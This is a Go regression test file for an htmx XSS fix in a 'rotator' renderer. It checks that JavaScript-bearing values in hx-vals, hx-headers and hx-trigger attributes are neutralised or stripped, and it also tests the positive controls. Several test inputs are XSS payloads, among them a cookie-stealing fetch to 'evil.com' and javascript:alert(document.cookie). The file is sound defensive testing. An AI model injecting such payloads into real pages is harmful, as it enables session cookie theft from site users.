package rotator_test

// rotator_htmx_value_xss_3221_test.go — regression guards for issue #3221 in
// the rotator package.
//
// VULNERABILITY: hx-vals / hx-headers with a "js:" prefix and hx-trigger with
// a "[jsFilter]" expression are evaluated as JavaScript by htmx when present
// in a view.Section.Attrs map that the rotator renders. The NAME-based
// safeAttrName gate passes these attribute names; the danger is VALUE-side.
//
// REMEDIATION: the rotator's Attrs iteration loop now calls
// sanitiseHTMXJSValSinkValue and sanitiseHTMXTriggerValue before emitting.
//
// NEGATIVE-CONTROL: tests FAIL on pre-fix code (no value-side check) and PASS
// with the fix. Must never be deleted or weakened.

import (
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/view"
	"github.com/inxpired/hexago-runtime/view/rotator"
)

// slideSectionHTML renders a rotator whose single slide contains a Section
// with the provided Attrs, and returns the raw HTML.
func slideSectionHTML(t *testing.T, attrs map[string]string) string {
	t.Helper()
	slides := []rotator.SlideOpts{
		{
			Content: view.Section{
				Tag:      view.SectionDiv,
				Attrs:    attrs,
				Children: []view.Node{view.Text{Value: "content"}},
			},
		},
	}
	return htmlOf(rotator.Rotator(rotator.RotatorOpts{Slides: slides}))
}

// =============================================================================
// hx-vals "js:" prefix neutralised
// =============================================================================

// TestRotatorHxValsJSPrefixNeutralised is the NEGATIVE-CONTROL regression test:
// a "js:..."-prefixed value in a Section's Attrs["hx-vals"] must be neutralised
// to "{}" by the rotator renderer (issue #3221).
func TestRotatorHxValsJSPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals js: prefix", "hx-vals", "js:{myVal: computeVal()}"},
		{"hx-vals JS: uppercase", "hx-vals", "JS:{myVal: computeVal()}"},
		{"hx-vals with leading whitespace", "hx-vals", "  js:{myVal: computeVal()}"},
		{"hx-headers js: prefix", "hx-headers", `js:{"X-My-Header": getHeader()}`},
		{"HX-VALS uppercase attr name", "HX-VALS", "js:{myVal: computeVal()}"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{tc.attrKey: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:{") {
				t.Errorf("rotator: hx-vals/hx-headers js: prefix survived for case %q (issue #3221);\n got: %s",
					tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("rotator: hx-vals/hx-headers value not neutralised to {} for case %q;\n got: %s",
					tc.name, got)
			}
		})
	}
}

// TestRotatorHxValsPlainJSONPassthrough is the POSITIVE CONTROL: plain JSON
// values in hx-vals / hx-headers must pass through unchanged.
func TestRotatorHxValsPlainJSONPassthrough(t *testing.T) {
	cases := []struct {
		key string
		val string
	}{
		{"hx-vals", `{"myVal": "hello"}`},
		{"hx-headers", `{"X-My-Header": "value"}`},
		{"hx-vals", `{}`},
	}
	for _, tc := range cases {
		t.Run(tc.key+"/"+tc.val, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{tc.key: tc.val})
			if !strings.Contains(got, tc.key+"=") {
				t.Errorf("rotator: %q attr was unexpectedly dropped; got: %s", tc.key, got)
			}
		})
	}
}

// =============================================================================
// hx-trigger "[jsFilter]" stripped
// =============================================================================

// TestRotatorHxTriggerBracketedFilterStripped is the NEGATIVE-CONTROL
// regression test: a "[jsExpr]" filter in an hx-trigger value must be stripped
// by the rotator renderer (issue #3221).
func TestRotatorHxTriggerBracketedFilterStripped(t *testing.T) {
	cases := []struct {
		name         string
		attrKey      string
		val          string
		wantStripped string
		wantKept     string
	}{
		{
			name:         "click with shiftKey filter",
			attrKey:      "hx-trigger",
			val:          "click[event.shiftKey]",
			wantStripped: "[event.shiftKey]",
			wantKept:     "click",
		},
		{
			name:         "mouseenter with attacker JS",
			attrKey:      "hx-trigger",
			val:          "mouseenter[fetch('https://evil.com?c='+document.cookie)]",
			wantStripped: "[fetch(",
			wantKept:     "mouseenter",
		},
		{
			name:         "HX-TRIGGER uppercase attr name",
			attrKey:      "HX-TRIGGER",
			val:          "click[jsExpr()]",
			wantStripped: "[jsExpr()]",
			wantKept:     "click",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{tc.attrKey: tc.val})
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("rotator: hx-trigger bracket filter %q survived (issue #3221);\n got: %s",
					tc.wantStripped, got)
			}
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("rotator: hx-trigger event name %q was unexpectedly stripped;\n got: %s",
					tc.wantKept, got)
			}
		})
	}
}

// TestRotatorHxTriggerPlainEventPassthrough is the POSITIVE CONTROL: plain
// hx-trigger values without bracket filters pass through unchanged.
func TestRotatorHxTriggerPlainEventPassthrough(t *testing.T) {
	cases := []struct {
		val  string
		want string
	}{
		{"click", `hx-trigger="click"`},
		{"keyup", `hx-trigger="keyup"`},
		{"click once", `hx-trigger="click once"`},
		{"book-updated from:body", `hx-trigger="book-updated from:body"`},
	}
	for _, tc := range cases {
		t.Run(tc.val, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{"hx-trigger": tc.val})
			if !strings.Contains(got, tc.want) {
				t.Errorf("rotator: hx-trigger plain event mangled; want %q;\n got: %s",
					tc.want, got)
			}
		})
	}
}

// =============================================================================
// #3221 gap (adversarial verify 2026-06-25): javascript: bypass +
// comma-in-filter mangle — rotator copy
// =============================================================================

// TestRotatorHxValsJavascriptPrefixNeutralised is the NEGATIVE-CONTROL test
// for the "javascript:" bypass in rotator's hx-vals / hx-headers handling
// (issue #3221 gap). FAILS on pre-fix code; PASSES with the fix.
func TestRotatorHxValsJavascriptPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
		val     string
	}{
		{"hx-vals javascript: plain", "hx-vals", "javascript:alert(document.cookie)"},
		{"hx-vals JAVASCRIPT: upper", "hx-vals", "JAVASCRIPT:alert(1)"},
		{"hx-vals Javascript: mixed", "hx-vals", "Javascript:alert(1)"},
		{"hx-vals leading space javascript:", "hx-vals", "  javascript:alert(1)"},
		{"hx-headers javascript: plain", "hx-headers", "javascript:alert(document.cookie)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{tc.attrKey: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "javascript:") {
				t.Errorf("rotator: javascript: prefix survived in output for case %q "+
					"(issue #3221 javascript: bypass);\n got: %s", tc.name, got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("rotator: value not neutralised to {} for case %q;\n got: %s",
					tc.name, got)
			}
		})
	}
}

// TestRotatorHxTriggerCommaInFilterNotSplit is the NEGATIVE-CONTROL test for
// the comma-in-filter mangle in rotator (issue #3221 gap). FAILS on pre-fix
// code; PASSES with the bracket-aware split.
func TestRotatorHxTriggerCommaInFilterNotSplit(t *testing.T) {
	cases := []struct {
		name         string
		val          string
		wantStripped string
		wantKept     string
	}{
		{
			name:         "comma inside filter quotes",
			val:          "click[fn('a,b')]",
			wantStripped: "b')",
			wantKept:     "click",
		},
		{
			name:         "comma inside filter no quotes",
			val:          "click[fn(a,b)]",
			wantStripped: "b)]",
			wantKept:     "click",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := slideSectionHTML(t, map[string]string{"hx-trigger": tc.val})
			if strings.Contains(got, tc.wantStripped) {
				t.Errorf("rotator: comma-in-filter produced stray %q "+
					"(issue #3221 bracket-split mangle) for case %q;\n got: %s",
					tc.wantStripped, tc.name, got)
			}
			if !strings.Contains(got, tc.wantKept) {
				t.Errorf("rotator: event name %q was unexpectedly stripped for case %q;\n got: %s",
					tc.wantKept, tc.name, got)
			}
		})
	}
}
